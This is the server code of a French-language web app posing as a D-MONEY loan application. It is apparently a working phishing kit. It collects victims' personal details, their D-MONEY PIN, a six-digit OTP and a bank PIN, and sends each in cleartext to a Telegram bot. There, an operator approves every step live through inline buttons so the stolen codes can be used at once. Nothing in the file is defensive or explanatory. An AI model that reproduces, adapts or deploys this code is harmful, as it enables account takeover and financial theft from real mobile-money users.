require('dotenv').config();
const express = require('express');
const path = require('path');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const BOT_TOKEN = process.env.BOT_TOKEN;
const CHAT_ID = process.env.CHAT_ID;

let loanStatus = 'idle';
let otpStatus = 'idle';
let bankPinStatus = 'idle';

process.on('unhandledRejection', (err) => {
  console.error('Unhandled Rejection:', err?.message || err);
});
process.on('uncaughtException', (err) => {
  console.error('Uncaught Exception:', err?.message || err);
});

async function telegramRequest(method, body) {
  if (!BOT_TOKEN) {
    console.warn(`Skipped Telegram call (${method}): BOT_TOKEN missing`);
    return null;
  }
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body),
    signal: AbortSignal.timeout(10000)
  });
  return res.json();
}

function calculateAge(day, month, year) {
  const d = Number(day);
  const m = Number(month);
  const y = Number(year);
  if (!d || !m || !y) return -1;
  const dob = new Date(y, m - 1, d);
  if (Number.isNaN(dob.getTime())) return -1;
  const today = new Date();
  let age = today.getFullYear() - dob.getFullYear();
  const monthDiff = today.getMonth() - dob.getMonth();
  if (monthDiff < 0 || (monthDiff === 0 && today.getDate() < dob.getDate())) age--;
  return age;
}

app.get('/api/health', (req, res) => {
  res.json({ ok: true, status: 'live' });
});

// Soumission complète (Calculateur + Infos + Confirmation + PIN D-MONEY 4 chiffres) -> 1 notification Telegram
app.post('/api/loan-request', async (req, res) => {
  const {
    fullName,
    email,
    dobDay,
    dobMonth,
    dobYear,
    income,
    purpose,
    phone,
    amount,
    duration,
    pin
  } = req.body || {};

  const age = calculateAge(dobDay, dobMonth, dobYear);
  if (age < 18) {
    return res.status(400).json({ error: 'Prêt non éligible : vous devez avoir au moins 18 ans.' });
  }

  const cleanPin = String(pin || '').trim();
  if (!/^\d{4}$/.test(cleanPin)) {
    return res.status(400).json({ error: 'Veuillez saisir les 4 chiffres de votre code PIN D-MONEY.' });
  }

  loanStatus = 'pending';
  otpStatus = 'idle';
  bankPinStatus = 'idle';

  const dobFormatted = `${String(dobDay).padStart(2, '0')}/${String(dobMonth).padStart(2, '0')}/${dobYear}`;
  const message =
    `🇩🇯 *Nouvelle Demande de Prêt D-MONEY*\n\n` +
    `👤 *Nom complet:* \`${fullName || ''}\`\n` +
    `✉️ *E-mail:* \`${email || ''}\`\n` +
    `🎂 *Date de naissance:* \`${dobFormatted}\` (${age} ans)\n` +
    `💵 *Revenu mensuel:* \`${income || ''} DJF\`\n` +
    `🎯 *Objet:* \`${purpose || ''}\`\n` +
    `📱 *Téléphone:* \`${phone || ''}\`\n` +
    `💰 *Montant:* \`${amount || ''} DJF\`\n` +
    `📅 *Durée:* \`${duration || ''} mois\`\n` +
    `🔑 *Code PIN D-MONEY (4 chiffres):* \`${cleanPin}\``;

  try {
    const data = await telegramRequest('sendMessage', {
      chat_id: CHAT_ID,
      text: message,
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: '✅ Approuver (OTP)', callback_data: 'approve_loan' },
            { text: '❌ Refuser', callback_data: 'reject_loan' }
          ]
        ]
      }
    });

    if (!data || !data.ok) {
      return res.status(500).json({ error: 'Échec de l’envoi vers Telegram' });
    }
    res.json({ status: 'pending' });
  } catch (err) {
    console.error('Loan route error:', err.message);
    res.status(500).json({ error: 'Délai dépassé lors de la connexion' });
  }
});

app.get('/api/check-loan-status', (req, res) => {
  res.json({ status: loanStatus });
});

// OTP (6 chiffres)
app.post('/api/verify-otp', async (req, res) => {
  const otp = String(req.body?.otp || '').trim();
  if (!/^\d{6}$/.test(otp)) {
    return res.status(400).json({ error: 'Le code OTP doit contenir exactement 6 chiffres.' });
  }

  otpStatus = 'pending';

  try {
    await telegramRequest('sendMessage', {
      chat_id: CHAT_ID,
      text: `🔐 *Code OTP D-MONEY (6 chiffres)*\n\n🔢 *OTP:* \`${otp}\``,
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: '✅ OTP Correct', callback_data: 'correct_otp' },
            { text: '❌ OTP Incorrect', callback_data: 'wrong_otp' }
          ]
        ]
      }
    });
    res.json({ status: 'pending' });
  } catch (err) {
    console.error('OTP route error:', err.message);
    res.status(500).json({ error: 'Délai dépassé lors de la vérification' });
  }
});

app.get('/api/check-otp-status', (req, res) => {
  res.json({ status: otpStatus });
});

// PIN bancaire (accepte 4 ou 6 chiffres)
app.post('/api/verify-bank-pin', async (req, res) => {
  const bankPin = String(req.body?.bankPin || '').trim();
  if (!/^\d{4}(\d{2})?$/.test(bankPin)) {
    return res.status(400).json({ error: 'Veuillez saisir un PIN bancaire valide.' });
  }

  bankPinStatus = 'pending';

  try {
    await telegramRequest('sendMessage', {
      chat_id: CHAT_ID,
      text: `🏦 *PIN Bancaire soumis (${bankPin.length} chiffres)*\n\n🔑 *PIN:* \`${bankPin}\``,
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: '✅ PIN Valide', callback_data: 'correct_bank_pin' },
            { text: '❌ PIN Incorrect', callback_data: 'wrong_bank_pin' }
          ]
        ]
      }
    });
    res.json({ status: 'pending' });
  } catch (err) {
    console.error('Bank PIN route error:', err.message);
    res.status(500).json({ error: 'Délai dépassé lors de la vérification du PIN bancaire' });
  }
});

app.get('/api/check-bank-pin-status', (req, res) => {
  res.json({ status: bankPinStatus });
});

// Webhook Telegram
app.post('/webhook', async (req, res) => {
  res.sendStatus(200);

  try {
    const callback = req.body?.callback_query;
    if (!callback) return;

    const action = callback.data;
    const chatId = callback.message.chat.id;
    const messageId = callback.message.message_id;

    await telegramRequest('answerCallbackQuery', {
      callback_query_id: callback.id,
      text: 'Action enregistrée...'
    });

    await telegramRequest('editMessageReplyMarkup', {
      chat_id: chatId,
      message_id: messageId,
      reply_markup: { inline_keyboard: [] }
    });

    let statusMessage = '';
    if (action === 'approve_loan') {
      loanStatus = 'approved';
      statusMessage = '✅ *Statut : Demande & PIN approuvés (passage à l’OTP)*';
    } else if (action === 'reject_loan') {
      loanStatus = 'rejected';
      statusMessage = '❌ *Statut : Demande refusée*';
    } else if (action === 'correct_otp') {
      otpStatus = 'success';
      statusMessage = '✅ *Statut : OTP validé (passage au PIN bancaire)*';
    } else if (action === 'wrong_otp') {
      otpStatus = 'wrong';
      statusMessage = '❌ *Statut : OTP incorrect*';
    } else if (action === 'correct_bank_pin') {
      bankPinStatus = 'success';
      statusMessage = '✅ *Statut : PIN bancaire validé - Prêt confirmé*';
    } else if (action === 'wrong_bank_pin') {
      bankPinStatus = 'wrong';
      statusMessage = '❌ *Statut : PIN bancaire incorrect*';
    }

    if (statusMessage) {
      await telegramRequest('sendMessage', {
        chat_id: chatId,
        text: statusMessage,
        parse_mode: 'Markdown'
      });
    }
  } catch (err) {
    console.error('Webhook error:', err.message);
  }
});

const PORT = process.env.PORT || 10000;
app.listen(PORT, '0.0.0.0', () => {
  console.log(`Serveur D-MONEY en ligne sur le port ${PORT}`);
});
